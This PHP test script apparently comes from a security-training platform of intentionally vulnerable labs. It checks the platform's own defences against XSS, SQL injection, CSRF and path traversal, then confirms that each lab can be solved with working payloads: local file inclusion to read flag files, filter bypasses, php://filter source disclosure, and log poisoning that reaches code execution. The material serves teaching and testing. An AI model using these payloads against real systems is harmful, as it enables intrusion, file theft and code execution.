<?php
// © 2026 NullTack — nulltack.com
// For authorised use only. See LICENSE.
// Dynamic suite: runs against a live server. Start the app, then:
//   NT_BASE=http://127.0.0.1:8099 php tests/dynamic.php
// Checks (a) the shell resists the attacks it teaches and (b) every lab is solvable.
declare(strict_types=1);

require __DIR__ . '/lib.php';
$BASE = \rtrim(\getenv('NT_BASE') ?: 'http://127.0.0.1:8099', '/');

$jar = \tempnam(\sys_get_temp_dir(), 'ntj');
/** @return array{status:int,headers:string,body:string} */
function http(string $method, string $url, array $opt = []): array
{
    global $jar;
    $ch = \curl_init($url);
    \curl_setopt_array($ch, [
        \CURLOPT_RETURNTRANSFER => true, \CURLOPT_HEADER => true,
        \CURLOPT_COOKIEJAR => $jar, \CURLOPT_COOKIEFILE => $jar,
        \CURLOPT_CUSTOMREQUEST => $method, \CURLOPT_FOLLOWLOCATION => false,
        \CURLOPT_HTTPHEADER => $opt['headers'] ?? [],
    ]);
    if (isset($opt['body'])) { \curl_setopt($ch, \CURLOPT_POSTFIELDS, $opt['body']); }
    $raw = (string) \curl_exec($ch);
    $hs = (int) \curl_getinfo($ch, \CURLINFO_HEADER_SIZE);
    $code = (int) \curl_getinfo($ch, \CURLINFO_HTTP_CODE);
    \curl_close($ch);
    return ['status' => $code, 'headers' => \substr($raw, 0, $hs), 'body' => \substr($raw, $hs)];
}
function csrf(string $base): string
{
    $r = http('GET', $base . '/labs/01');
    \preg_match('/[a-f0-9]{64}/', $r['body'], $m);
    return $m[0] ?? '';
}

echo "== SHELL SECURITY ==\n";
$r = http('GET', $BASE . '/');
T::check('D-H1', 'CSP header present', \stripos($r['headers'], 'Content-Security-Policy:') !== false);
T::check('D-H2', 'X-Frame-Options DENY', \stripos($r['headers'], 'X-Frame-Options: DENY') !== false);
T::check('D-H3', 'X-Content-Type-Options nosniff', \stripos($r['headers'], 'nosniff') !== false);

foreach (['/labs/../config/app.php', '/labs/99', '/labs/%2e%2e', '/labs/01/../../etc/passwd'] as $p) {
    $rr = http('GET', $BASE . $p);
    T::check('D-TR', "shell route rejects {$p} (got {$rr['status']})", \in_array($rr['status'], [404, 400], true), (string) $rr['status']);
}

$c = csrf($BASE);
$noCsrf = http('POST', $BASE . '/labs/01/tasks/t1/submit', ['body' => 'answer=x']);
T::eq('D-CSRF1', 'POST without CSRF -> 403', 403, $noCsrf['status']);
$badCsrf = http('POST', $BASE . '/labs/01/tasks/t1/submit', ['body' => 'answer=x&_csrf=deadbeef']);
T::eq('D-CSRF2', 'POST with wrong CSRF -> 403', 403, $badCsrf['status']);

// XSS: submit a script payload as an answer; it must never come back unescaped.
$xss = http('POST', $BASE . '/labs/01/tasks/t1/submit',
    ['headers' => ['X-Requested-With: fetch', 'Content-Type: application/x-www-form-urlencoded'],
     'body' => 'answer=' . \rawurlencode('<script>alert(1)</script>') . '&_csrf=' . $c]);
$dash = http('GET', $BASE . '/labs/01');
T::check('D-XSS1', 'script payload never reflected unescaped', !\str_contains($xss['body'] . $dash['body'], '<script>alert(1)</script>'));

// SQLi: an injection string is just a wrong answer, no error, DB intact.
$sqli = http('POST', $BASE . '/labs/01/tasks/t1/submit',
    ['headers' => ['X-Requested-With: fetch', 'Content-Type: application/x-www-form-urlencoded'],
     'body' => 'answer=' . \rawurlencode("' OR '1'='1") . '&_csrf=' . $c]);
T::check('D-SQLI1', "SQLi string handled safely (status {$sqli['status']})", $sqli['status'] === 200 && \str_contains($sqli['body'], '"correct":false'));

echo "== LAB SOLVABILITY (the exploits must work) ==\n";
$V = $BASE . '/vuln';
$sol = [
    ['L1', $V . '/lab01.php?page=' . \rawurlencode('../secret/flag01.txt'), 'NT{lfi_reads_any_file_you_name}'],
    ['L3', $V . '/lab03.php?theme=' . \rawurlencode('remote/evil.txt'), 'NT{remote_include_needs_the_switch}'],
    ['L5a', $V . '/lab05.php?level=1&page=' . \rawurlencode('....//secret/flag05.txt'), 'NT{filters_are_not_allowlists}'],
    ['L5b', $V . '/lab05.php?level=3&page=' . \rawurlencode('%2e%2e%2fsecret%2fflag05.txt'), 'NT{filters_are_not_allowlists}'],
    ['L6', $V . '/lab06.php?page=' . \rawurlencode('../secret/flag06.txt'), 'NT{null_byte_died_in_php_5_3_4}'],
    ['L7', $V . '/playground.php?page=' . \rawurlencode('../lab01/secret/flag01.txt'), 'NT{lfi_reads_any_file_you_name}'],
];
foreach ($sol as [$id, $url, $flag]) {
    $rr = http('GET', $url);
    T::check('D-SOL-' . $id, "exploit yields {$flag}", \str_contains($rr['body'], $flag));
}
// Lab 02 needs a base64 decode
$r2 = http('GET', $V . '/lab02.php?page=' . \rawurlencode('php://filter/convert.base64-encode/resource=config'));
\preg_match('#[A-Za-z0-9+/]{40,}={0,2}#', $r2['body'], $mm);
$dec = $mm ? \base64_decode($mm[0]) : '';
T::check('D-SOL-L2', 'php://filter discloses the flag', \str_contains($dec, 'NT{source_leak_is_not_execution}'));
// Lab 04 log poisoning
http('GET', $V . '/lab04.php?log=' . \rawurlencode("<?php echo file_get_contents('secret/flag04.txt'); ?>"));
$r4 = http('GET', $V . '/lab04.php?page=' . \rawurlencode('../lab04/access.log'));
T::check('D-SOL-L4', 'log poisoning reaches RCE and the flag', \str_contains($r4['body'], 'NT{logs_you_control_become_code}'));

echo "== SECURE FILTER BLOCKS (level 4) ==\n";
$r5 = http('GET', $V . '/lab05.php?level=4&page=' . \rawurlencode('../secret/flag05.txt'));
T::check('D-SEC-L5', 'level-4 realpath check blocks traversal', !\str_contains($r5['body'], 'NT{filters_are_not_allowlists}') && \str_contains($r5['body'], 'Rejected'));
$r6 = http('GET', $V . '/lab06.php?page=' . \rawurlencode("x\0.php"));
T::check('D-SEC-L6', 'null byte path rejected (PHP 8)', \stripos($r6['body'], 'null byte') !== false);

@\unlink($jar);
exit(T::summary());
